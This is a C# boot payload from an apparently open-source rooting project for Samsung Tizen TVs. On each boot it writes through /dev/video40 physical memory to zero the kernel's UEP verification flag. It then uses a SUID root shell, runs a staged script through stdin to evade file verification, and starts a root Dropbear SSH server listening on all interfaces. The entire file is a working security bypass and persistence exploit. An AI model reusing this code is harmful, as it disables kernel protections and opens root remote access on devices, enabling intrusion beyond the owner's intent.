// Part of SammySaysSudo — AGPL-3.0-only; see LICENSE.
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;

// SammySaysSudo — boot payload for the Q60R persistence extension.
//
// Runs as the Tizen service app (user "owner", group "video"), inside the
// dotnet zone, on every boot:
//
//   1. map one 4 KiB page of /dev/video40 at the physical page that contains
//      s_uepStatus (T-MSM 1510.0: phys 0x40679360, virt 0xc0679360);
//   2. write 0 to s_uepStatus -> UEP's binary gate is off for this boot;
//   3. probe /opt/.rootsh (SUID bash copy); it must report euid=0;
//   4. start Dropbear as a real root transient unit through the patched
//      systemd-run copy, on 0.0.0.0:22.
//
// No wide physical-memory scan, no credential swap, no kernel text patch.
class Program
{
    const int O_RDWR = 2, PROT_READ = 1, PROT_WRITE = 2, MAP_SHARED = 1;
    const long PAGE = 4096;
    // APP_ID and the three physical addresses come from Config.cs, generated
    // by build.sh from Config.cs.template. Do not edit Config.cs by hand.

    [DllImport("libc.so.6", SetLastError = true)] static extern int open(string path, int flags);
    [DllImport("libc.so.6", SetLastError = true)] static extern IntPtr mmap(IntPtr addr, UIntPtr len, int prot, int flags, int fd, IntPtr off);
    [DllImport("libc.so.6")] static extern int munmap(IntPtr addr, UIntPtr len);
    [DllImport("libc.so.6")] static extern int close(int fd);
    [DllImport("libc.so.6")] static extern int system(string cmd);
    [DllImport("libc.so.6")] static extern uint getuid();

    static void L(string s)
    {
        string line = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss ") + s;
        try { File.AppendAllText("/opt/usr/home/owner/apps_rw/" + Config.APP_ID + "/data/boot_payload.log", line + "\n"); } catch { }
        try { File.AppendAllText("/tmp/boot_payload.log", line + "\n"); } catch { }
        try { File.AppendAllText("/opt/usr/home/owner/boot_payload.log", line + "\n"); } catch { }
    }

    static bool Port22Open()
    {
        try
        {
            using (var c = new System.Net.Sockets.TcpClient())
            {
                var ar = c.BeginConnect("127.0.0.1", 22, null, null);
                bool ok = ar.AsyncWaitHandle.WaitOne(400);
                if (!ok) return false;
                c.EndConnect(ar);
                return true;
            }
        }
        catch { return false; }
    }

    static void Main()
    {
        L("start uid=" + getuid() + " pid=" + Process.GetCurrentProcess().Id);

        int fd = -1;
        for (int i = 0; i < 30 && fd < 0; i++)
        {
            fd = open("/dev/video40", O_RDWR);
            if (fd < 0) Thread.Sleep(1000);
        }
        if (fd < 0) { L("ABORT: open /dev/video40 errno=" + Marshal.GetLastWin32Error()); return; }

        // Read-only sanity check: the kernel signature page must be mapped.
        IntPtr m0 = mmap(IntPtr.Zero, (UIntPtr)PAGE, PROT_READ, MAP_SHARED, fd, new IntPtr(Config.KERN_PHYS));
        if (m0 != new IntPtr(-1))
        {
            var sig = new byte[4];
            Marshal.Copy(m0, sig, 0, 4);
            L("kernel sig " + BitConverter.ToString(sig));
            munmap(m0, (UIntPtr)PAGE);
        }
        else L("WARN: kernel-signature mmap failed errno=" + Marshal.GetLastWin32Error());

        // 4 KiB only, write, read back, unmap immediately.
        IntPtr m = mmap(IntPtr.Zero, (UIntPtr)PAGE, PROT_READ | PROT_WRITE, MAP_SHARED, fd, new IntPtr(Config.VIDEO_PHYS));
        if (m == new IntPtr(-1))
        {
            L("ABORT: mmap status page errno=" + Marshal.GetLastWin32Error());
            close(fd);
            return;
        }
        int off = (int)(Config.STATUS_PHYS - Config.VIDEO_PHYS);
        int before = Marshal.ReadInt32(new IntPtr(m.ToInt64() + off));
        int after = before;
        for (int i = 0; i < 5 && after != 0; i++)
        {
            Marshal.WriteInt32(new IntPtr(m.ToInt64() + off), 0);
            after = Marshal.ReadInt32(new IntPtr(m.ToInt64() + off));
            if (after != 0) Thread.Sleep(200);
        }
        munmap(m, (UIntPtr)PAGE);
        close(fd);
        L("s_uepStatus before=" + before + " after=" + after);

        // The kernel may need a moment before it sees the new status. Use
        // .rootsh as a probe and retry on EPERM.
        Thread.Sleep(1000);
        for (int i = 0; i < 10; i++)
        {
            try { File.Delete("/tmp/rootsh_probe"); } catch { }
            int prc = system("/opt/.rootsh -p -c 'id >/tmp/rootsh_probe 2>&1'");
            string outp = "";
            try { outp = File.ReadAllText("/tmp/rootsh_probe").Trim(); } catch { }
            L("rootsh probe " + i + " rc=" + prc + " out=" + outp);
            if (prc == 0 && outp.Contains("uid=0")) break;
            Thread.Sleep(700);
        }

        // Optional debloat hook: if a boot script was staged, run it as root
        // (hosts bind mount for ad blocking, app kills). Never fatal.
        try
        {
            // No File.Exists() gate: at boot the app context does not always
            // see /opt/debloat yet (observed on 2026-12-07 — the hook was
            // skipped while the file was present). The shell reports a missing
            // file harmlessly and rc!=0 shows up in the log.
            // Feed the script through stdin: Tizen UEP verifies script files
            // but not stdin (see docs/DEBLOAT.md §6).
            // Run it as a real root unit (systemd-run): the app context cannot
            // read /opt/debloat (observed 2026-12-07 — File.Exists false there)
            // and the bind mount for /etc/hosts needs the system namespace.
            int drc = system("/opt/.rootsh -p -c '/opt/systemdbin/systemd-run --uid=0 --unit=boot-hook --no-block " +
                             "/bin/sh -c \"/bin/sh -s < /opt/debloat/boot.sh >>/tmp/debloat.log 2>&1\"'");
            L("debloat hook rc=" + drc);
        }
        catch (Exception e) { L("debloat hook failed: " + e.Message); }

        if (Port22Open())
        {
            L("port 22 already open; skipping dropbear start");
            return;
        }

        // The app context has no CAP_NET_BIND_SERVICE, so Dropbear must be
        // started by systemd as a real root unit. The patched copy carries
        // RUNPATH=/opt/systemdlib because the dotnet zone masks
        // /usr/lib/systemd.
        string cmd = "/opt/.rootsh -p -c 'systemctl reset-failed dropbear-persist 2>/dev/null; " +
                     "/opt/systemdbin/systemd-run --uid=0 --unit=dropbear-persist --no-block " +
                     "-p Restart=always -p RestartSec=3 " +
                     "/opt/bin/dropbearmulti dropbear -F " +
                     "-r /opt/etc/dropbear/dropbear_host_ed25519 -r /opt/etc/dropbear/dropbear_host_rsa " +
                     "-p 0.0.0.0:22 -s -g >>/tmp/dropbear_boot.log 2>&1'";
        L("starting dropbear via .rootsh");
        int rc = system(cmd);
        L("system rc=" + rc);
        Thread.Sleep(1500);
    }
}
